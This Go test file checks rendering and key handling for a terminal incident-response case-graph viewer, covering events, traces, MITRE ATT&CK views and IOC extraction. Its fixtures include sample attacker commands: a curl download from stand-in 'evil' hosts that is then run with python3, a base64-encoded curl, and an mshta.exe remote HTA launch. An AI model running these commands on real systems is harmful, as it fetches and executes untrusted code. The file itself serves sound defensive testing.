package main

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestClipAndPadRunes(t *testing.T) {
	if got := clipRunes("hello\nworld", 20); got != "hello world" {
		t.Fatalf("unexpected clip: %q", got)
	}
	if got := clipRunes("abcdefghijklmno", 8); got != "abcde..." {
		t.Fatalf("unexpected ellipsis clip: %q", got)
	}
	if got := padRunes("hi", 5); len([]rune(got)) != 5 {
		t.Fatalf("expected padded width 5, got %d (%q)", len([]rune(got)), got)
	}
}

func TestVisibleRuneLenAndRenderBoxAlignment(t *testing.T) {
	styled := ansiAccent + "hello" + ansiReset + " " + ansiRed + "world" + ansiReset
	if got := visibleRuneLen(styled); got != 11 {
		t.Fatalf("expected visible length 11, got %d", got)
	}
	box := renderBox("Events (2)", "FINDINGS", []string{styled, "short"}, 40, 5, true, ansiAccent)
	if len(box) != 5 {
		t.Fatalf("expected box height 5, got %d", len(box))
	}
	for i, ln := range box {
		if got := visibleRuneLen(ln); got != 40 {
			t.Fatalf("line %d width mismatch: got %d, want 40 (%q)", i, got, ln)
		}
	}
	spark := renderSparkline([]int{0, 2, 5, 10, 3, 1}, 12)
	if got := visibleRuneLen(spark); got != 12 {
		t.Fatalf("expected sparkline width 12, got %d", got)
	}
}

func TestRenderEventsAndLeadupView(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary: GraphSummary{
			DBPath:     "case.db",
			Events:     12,
			Findings:   3,
			Nodes:      4,
			Edges:      5,
			Traces:     1,
			HostsCount: 2,
			SevCounts:  map[string]int{"critical": 1, "high": 1, "medium": 1},
			Sparkline:  []int{1, 2, 5, 3, 8, 2},
			TimeStart:  "2026-12-01 10:00:00",
			TimeEnd:    "2026-12-01 10:15:00",
		},
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", Text: "curl http://evil/ldap.py -o ldap.py", Severity: "high", RuleName: "curl"},
			{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Source: "auth.log", Text: "python3 ldap.py", Severity: "critical", RuleName: "exec"},
		},
		SelectedEventIdx: 1,
		PinnedEvents:     map[int]bool{2: true},
		Leadup: &EventLeadup{
			Target:      EventListItem{ID: 2, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			LinkedNodes: []Node{{ID: 1, NodeType: "artifact", Label: "ldap.py"}},
			Steps: []LeadupStep{
				{StepIndex: 1, EventID: 1, Stage: "trace", Reason: "TRACE:ORIGIN-001", TS: "2026-12-01 10:00:00", Host: "web01", Text: "curl http://evil/ldap.py -o ldap.py"},
				{StepIndex: 2, EventID: 2, Stage: "target", Reason: "TARGET EVENT", IsTarget: true, TS: "2026-12-01 10:02:00", Host: "web01", Text: "python3 ldap.py"},
			},
		},
		LeadupSelIdx: 1,
	}

	out := RenderScreen(app, 110, 32)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "[1] Events & Trace", "Activity Timeline", "PIN:1", "TRACE:ORIGIN-001", "TARGET", "python3 ldap.py", "↓"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected events view to contain %q", needle)
		}
	}

	app.openExtractModal()
	outExt := RenderScreen(app, 110, 32)
	if !strings.Contains(outExt, "Extract Copyable Report / CSV") || !strings.Contains(outExt, "pinned") {
		t.Fatalf("expected smart extract modal pre-filled for pinned events")
	}
}

func TestRenderThreePaneLayoutAndModal(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Summary: GraphSummary{
			DBPath: "case.db",
			Nodes:  2,
			Edges:  1,
			Events: 1,
			Traces: 1,
		},
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high", InDegree: 0, OutDegree: 1, EventCount: 1, TraceCount: 1},
			{ID: 2, NodeKey: "ip:10.10.10.50", NodeType: "ip", Label: "10.10.10.50", Severity: "high", InDegree: 1, OutDegree: 0, EventCount: 1, TraceCount: 1},
		},
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			OutboundEdges: []Edge{
				{ID: 10, SrcNodeID: 1, DstNodeID: 2, RelType: "SSH_TO", SrcType: "host", SrcLabel: "web01", DstType: "ip", DstLabel: "10.10.10.50", TS: "2026-12-01 10:00:00", TraceCode: "SEQ-001"},
			},
			Events: []EventItem{
				{ID: 5, TS: "2026-12-01 10:00:00", Host: "web01", Source: "auth.log", LineNo: 12, Text: "ssh svc@10.10.10.50", Role: "command_exec"},
			},
			Traces: []TraceItem{
				{ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Cred -> SSH", Severity: "critical", Steps: []TraceStep{{StepIndex: 1, Stage: "pivot", Summary: "SSH pivot"}}},
			},
		},
		FocusPane:    PaneGraph,
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	out := RenderScreen(app, 100, 30)
	for _, needle := range []string{"MOTLHALA CASE GRAPH", "web01", "SSH_TO", "10.10.10.50", "SEQ-001", "ssh svc@10.10.10.50"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected rendered frame to contain %q", needle)
		}
	}

	app.InspectorTab = TabTraces
	outTr := RenderScreen(app, 100, 30)
	if !strings.Contains(outTr, "Cred -> SSH") {
		t.Fatalf("expected Traces tab to contain trace title")
	}

	app.Modal = &ModalState{Kind: ModalHelp, Title: "Keybindings Help"}
	outHelp := RenderScreen(app, 100, 30)
	if !strings.Contains(outHelp, "Keybindings Help") {
		t.Fatalf("expected Help modal overlay")
	}
}

func TestRPCResponseDecode(t *testing.T) {
	raw := `{"id":1,"ok":true,"result":{"nodes":[{"id":1,"node_key":"host:web01","node_type":"host","label":"web01","severity":"high"}]}}`
	var resp rpcResponse
	if err := json.Unmarshal([]byte(raw), &resp); err != nil {
		t.Fatalf("unmarshal failed: %v", err)
	}
	if !resp.OK {
		t.Fatalf("expected ok=true")
	}
	var payload struct {
		Nodes []Node `json:"nodes"`
	}
	if err := json.Unmarshal(resp.Result, &payload); err != nil {
		t.Fatalf("result unmarshal failed: %v", err)
	}
	if len(payload.Nodes) != 1 || payload.Nodes[0].Label != "web01" {
		t.Fatalf("unexpected decoded nodes: %+v", payload.Nodes)
	}
}

func TestParseKeysMultiAndSS3(t *testing.T) {
	burst := []byte("\x1b[B\x1b[Bjj\x1bOA\x1b[1;5D\x1b[5~\x1b[Z\x1b[200~")
	evs, consumed := parseKeys(burst)
	if consumed != len(burst) {
		t.Fatalf("expected all %d bytes consumed, got %d", len(burst), consumed)
	}
	want := []KeyEvent{
		{Kind: KeyDown},
		{Kind: KeyDown},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyRune, Rune: 'j'},
		{Kind: KeyUp},
		{Kind: KeyLeft},
		{Kind: KeyPgUp},
		{Kind: KeyShiftTab},
	}
	if len(evs) != len(want) {
		t.Fatalf("expected %d events, got %d: %+v", len(want), len(evs), evs)
	}
	for i := range want {
		if evs[i] != want[i] {
			t.Fatalf("event %d mismatch: got %+v, want %+v", i, evs[i], want[i])
		}
	}

	partial := []byte{'a', 0xc3}
	evs2, c2 := parseKeys(partial)
	if c2 != 1 || len(evs2) != 1 || evs2[0].Rune != 'a' {
		t.Fatalf("unexpected partial UTF-8 parse: consumed=%d evs=%+v", c2, evs2)
	}
}

func TestInspectorCacheAndCappedHeader(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
		},
		Detail: &NodeDetail{
			Node:          Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high"},
			InboundEdges:  []Edge{{ID: 1, SrcType: "ip", SrcLabel: "10.0.0.1", RelType: "SSH_TO", DstType: "host", DstLabel: "web01"}},
			OutboundEdges: []Edge{{ID: 2, SrcType: "host", SrcLabel: "web01", RelType: "SSH_TO", DstType: "ip", DstLabel: "10.0.0.2"}},
			TotalInbound:  12,
			TotalOutbound: 45,
			Events:        []EventItem{{ID: 1, TS: "2026-12-01 10:00:00", Role: "cmd", Source: "auth", LineNo: 1, Text: "ssh 10.0.0.2"}},
		},
		InspectorTab: TabEvents,
	}
	app.GraphRows = buildGraphRows(app.Detail)

	lines1 := app.buildInspectorLines(80)
	lines2 := app.buildInspectorLines(80)
	if len(lines1) == 0 || &lines1[0] != &lines2[0] {
		t.Fatalf("expected cached inspector lines slice to be reused")
	}

	out := RenderScreen(app, 100, 24)
	if !strings.Contains(out, "in:1/12") || !strings.Contains(out, "out:1/45") {
		t.Fatalf("expected capped edge counts in header, got: %s", out)
	}

	app.Nodes = append(app.Nodes, Node{ID: 2, NodeKey: "host:db01", NodeType: "host", Label: "db01"})
	app.SelectedNodeIdx = 1
	app.LoadingNodeID = 2
	outLoad := RenderScreen(app, 100, 24)
	if !strings.Contains(outLoad, "loading...") || !strings.Contains(outLoad, "Focus: [HOST] web01") {
		t.Fatalf("expected stable focus header with loading indicator on right")
	}
}

func TestTracesDecodedBase64ToggleAndExtractDefault(t *testing.T) {
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewGraph,
		FocusPane:    PaneInspector,
		InspectorTab: TabTraces,
		ShowDecoded:  true,
		Detail: &NodeDetail{
			Node: Node{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "critical"},
			Traces: []TraceItem{
				{
					ID: 1, TraceID: "SEQ-001", Kind: "sequence", Title: "Encoded Exec", Severity: "critical",
					Steps: []TraceStep{
						{
							StepIndex: 1, Stage: "exec", Summary: "Base64 command",
							EventTS:      "2026-12-01 10:00:00",
							EventText:    "echo Y3VybCBodHRwOi8vZXZpbC50ZXN0 | base64 -d",
							EventDecoded: "curl http://evil.test",
						},
					},
				},
			},
		},
	}
	onOut := RenderScreen(app, 110, 30)
	if !strings.Contains(onOut, "[B64]") || !strings.Contains(onOut, "curl http://evil.test") || !strings.Contains(onOut, "B:b64 ON") {
		t.Fatalf("expected decoded base64 text in Traces tab when ShowDecoded=true, got: %s", onOut)
	}

	app.ShowDecoded = false
	offOut := RenderScreen(app, 110, 30)
	if strings.Contains(offOut, "curl http://evil.test") || !strings.Contains(offOut, "press B to show") || !strings.Contains(offOut, "B:b64 OFF") {
		t.Fatalf("expected hidden base64 prompt in Traces tab when ShowDecoded=false, got: %s", offOut)
	}

	app.ShowDecoded = true
	app.openExtractModal()
	if app.Modal == nil || app.Modal.Fields[0].Value != "node_traces" || app.Modal.Fields[4].Value != "y" {
		t.Fatalf("expected extract modal to default to node_traces + Decode B64=y, got: %+v", app.Modal)
	}

	// Verify Lead-Up Trace also displays decoded Base64 sub-line
	app.Modal = nil
	app.ActiveView = ViewEvents
	app.Leadup = &EventLeadup{
		Target: EventListItem{ID: 7, TS: "2026-12-01 10:00:00", Host: "web01"},
		Steps: []LeadupStep{
			{StepIndex: 1, EventID: 7, Stage: "target", IsTarget: true, TS: "2026-12-01 10:00:00", Host: "web01", Text: "echo ...", DecodedText: "curl http://evil.test/ldap.py"},
		},
	}
	luOut := RenderScreen(app, 110, 28)
	if !strings.Contains(luOut, "curl http://evil.test/ldap.py") || !strings.Contains(luOut, "[B64]") {
		t.Fatalf("expected Lead-Up Trace to render decoded Base64 line")
	}
}

func TestSanitizeControlAndEmbeddedANSI(t *testing.T) {
	dirty := "bad\x1b[31mred\x1b[0m\x08\x00\x1b]0;title\x07ok"
	clean := sanitizeOneLine(dirty)
	if strings.ContainsRune(clean, '\x1b') || strings.ContainsRune(clean, '\x08') || strings.ContainsRune(clean, '\x00') {
		t.Fatalf("sanitizeOneLine leaked control/escape chars: %q", clean)
	}
	if !strings.Contains(clean, "badred") || !strings.Contains(clean, "ok") {
		t.Fatalf("sanitizeOneLine mangled text: %q", clean)
	}
	box := renderBox("Test", "", []string{clean}, 32, 3, true, ansiAccent)
	for i, ln := range box {
		if got := visibleRuneLen(ln); got != 32 {
			t.Fatalf("row %d width mismatch: got %d, want 32", i, got)
		}
	}
}

func TestNodesPaneTableAndExplicitRowAddressing(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewGraph,
		FocusPane:  PaneNodes,
		TypeFilter: "host",
		Nodes: []Node{
			{ID: 1, NodeKey: "host:web01", NodeType: "host", Label: "web01", Severity: "high", InDegree: 1, OutDegree: 3, EventCount: 12},
			{ID: 2, NodeKey: "host:db01", NodeType: "host", Label: "db01", Severity: "medium", InDegree: 2, OutDegree: 0, EventCount: 4},
		},
	}
	out := RenderScreen(app, 110, 26)
	for _, needle := range []string{"\x1b[?2026h", "\x1b[?2026l", "\x1b[1;1H", "\x1b[2;1H", "TYPE", "NODE", "DEG", "EV", "ALL", "HOST", "CRED", "ARTF", "1/2 · HOST"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected rendered Nodes view to contain %q", needle)
		}
	}
}

func TestMitreAttackLinksRenderedInTUI(t *testing.T) {
	ref := MitreRef{
		ID:     "T1218.005",
		Name:   "Mshta",
		Tactic: "Defense Evasion",
		URL:    "https://attack.mitre.org/techniques/T1218/005/",
	}
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneLeadup,
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-10 10:00:00", Host: "wkst01", Severity: "high", RuleName: "MSHTA", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}, Text: "mshta.exe https://x/a.hta"},
		},
		Leadup: &EventLeadup{
			Target: EventListItem{ID: 1, TS: "2026-12-10 10:00:00", Host: "wkst01"},
			Steps: []LeadupStep{
				{StepIndex: 1, EventID: 1, Stage: "target", IsTarget: true, TS: "2026-12-10 10:00:00", Host: "wkst01", Text: "mshta.exe https://x/a.hta", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}},
			},
		},
	}
	evOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"[T1218.005]", "[ATT&CK]", "Mshta", "https://attack.mitre.org/techniques/T1218/005/"} {
		if !strings.Contains(evOut, needle) {
			t.Fatalf("expected Events/Lead-Up view to contain %q", needle)
		}
	}

	app.ActiveView = ViewGraph
	app.FocusPane = PaneInspector
	app.InspectorTab = TabTraces
	app.Detail = &NodeDetail{
		Node: Node{ID: 1, NodeKey: "host:wkst01", NodeType: "host", Label: "wkst01", Severity: "high"},
		Traces: []TraceItem{
			{
				ID: 1, TraceID: "SEQ-001", Title: "LOLBin Chain", Kind: "sequence", Severity: "high",
				Steps: []TraceStep{
					{StepIndex: 1, Stage: "exec", RuleID: "art_t1218_005_mshta", Severity: "high", Summary: "MSHTA", EventTS: "2026-12-10 10:00:00", EventText: "mshta.exe https://x/a.hta", MitreTechniques: "T1218.005", MitreAttack: []MitreRef{ref}},
				},
			},
		},
	}
	grOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"[T1218.005]", "[ATT&CK]", "Defense Evasion", "https://attack.mitre.org/techniques/T1218/005/"} {
		if !strings.Contains(grOut, needle) {
			t.Fatalf("expected Graph Traces view to contain %q", needle)
		}
	}
}

func TestMitreBreakdownViewAndFilterNavigation(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewMitre,
		FocusPane:  PaneMitreTactics,
		Mitre: MitreBreakdown{
			TotalFindings:   3,
			TotalTechniques: 2,
			TotalTactics:    2,
			Tactics: []MitreTacticStat{
				{Tactic: "Defense Evasion", Findings: 2, Events: 2, Techniques: 1, Hosts: 1, MaxSeverity: "high"},
				{Tactic: "Credential Access", Findings: 1, Events: 1, Techniques: 1, Hosts: 1, MaxSeverity: "critical"},
			},
			Techniques: []MitreTechStat{
				{ID: "T1218.005", Name: "Mshta", Tactic: "Defense Evasion", URL: "https://attack.mitre.org/techniques/T1218/005/", Findings: 2, Events: 2, Hosts: []string{"wkst01"}, MaxSeverity: "high"},
				{ID: "T1003.001", Name: "LSASS Memory", Tactic: "Credential Access", URL: "https://attack.mitre.org/techniques/T1003/001/", Findings: 1, Events: 1, Hosts: []string{"wkst01"}, MaxSeverity: "critical"},
			},
		},
	}

	out := RenderScreen(app, 120, 28)
	for _, needle := range []string{
		"[3] MITRE ATT&CK",
		"ALL TACTICS",
		"Defense Evasion",
		"Credential Access",
		"T1218.005",
		"Mshta",
		"https://attack.mitre.org/techniques/T1218/005/",
		"wkst01",
	} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected MITRE view to contain %q", needle)
		}
	}

	// Select Defense Evasion tactic, switch to Techniques pane, press Enter -> filters Events by T1218.005
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	if app.SelectedTacticIdx != 1 {
		t.Fatalf("expected SelectedTacticIdx=1, got %d", app.SelectedTacticIdx)
	}
	if len(app.filteredMitreTechs()) != 1 || app.filteredMitreTechs()[0].ID != "T1218.005" {
		t.Fatalf("expected filtered techs to contain only T1218.005, got %+v", app.filteredMitreTechs())
	}
	handleKey(app, nil, KeyEvent{Kind: KeyTab}, nil)
	if app.FocusPane != PaneMitreTechs {
		t.Fatalf("expected PaneMitreTechs focus after Tab, got %v", app.FocusPane)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.ActiveView != ViewEvents || app.MitreFilter != "T1218.005" {
		t.Fatalf("expected ViewEvents with MitreFilter=T1218.005, got view=%v filter=%q", app.ActiveView, app.MitreFilter)
	}

	evFiltered := RenderScreen(app, 120, 28)
	if !strings.Contains(evFiltered, "ATT&CK:T1218.005") {
		t.Fatalf("expected active ATT&CK filter badge in Events header")
	}

	// Pressing 'M' while in Events with an active filter clears it
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'M'}, nil)
	if app.MitreFilter != "" {
		t.Fatalf("expected M to clear MitreFilter, got %q", app.MitreFilter)
	}
}

func TestIOCExtractModalShortcutAndPrefill(t *testing.T) {
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewEvents,
		FocusPane:    PaneEventList,
		MitreFilter:  "T1105",
		FindingsOnly: true,
		ShowDecoded:  true,
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract {
		t.Fatalf("expected ModalIOCExtract on 'i', got %+v", app.Modal)
	}
	if app.Modal.Fields[0].Value != "fqdn,ip" || app.Modal.Fields[4].Value != "T1105" || app.Modal.Fields[3].Value != "y" {
		t.Fatalf("unexpected modal prefills: %+v", app.Modal.Fields)
	}
	out := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Extract Specific IOCs to CSV", "fqdn,ip", "T1105", "i:IOCs"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected IOC extract modal render to contain %q", needle)
		}
	}
}

func TestHostPickerModalAndFilteredIOCPrefill(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary:    GraphSummary{Events: 30, HostsCount: 3, TotalHosts: 3},
		AvailableHosts: []HostStat{
			{Host: "web01", Events: 10, Findings: 5, Critical: 1, High: 2},
			{Host: "app02", Events: 12, Findings: 3, Critical: 0, High: 1},
			{Host: "db03", Events: 8, Findings: 2, Critical: 1, High: 0},
		},
	}

	// Open Host Picker with 'H', select web01 and db03, press Enter to apply
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'H'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalHostPicker {
		t.Fatalf("expected ModalHostPicker on 'H', got %+v", app.Modal)
	}
	pickerOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Focus Hosts", "web01", "app02", "db03"} {
		if !strings.Contains(pickerOut, needle) {
			t.Fatalf("expected Host Picker render to contain %q", needle)
		}
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil) // toggle web01
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)            // app02
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)            // db03
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil) // toggle db03
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)

	if len(app.FocusHosts) != 2 || app.FocusHosts[0] != "web01" || app.FocusHosts[1] != "db03" {
		t.Fatalf("expected FocusHosts=[web01 db03], got %v", app.FocusHosts)
	}

	evOut := RenderScreen(app, 120, 28)
	if !strings.Contains(evOut, "HOSTS:web01,db03") {
		t.Fatalf("expected HOSTS:web01,db03 badge in Events view")
	}

	// Press 'i' -> IOC Extract modal prefills Hosts field with "web01,db03"
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract {
		t.Fatalf("expected ModalIOCExtract on 'i'")
	}
	if got := app.Modal.Fields[6].Value; got != "web01,db03" {
		t.Fatalf("expected Hosts field to prefill 'web01,db03', got %q", got)
	}
}
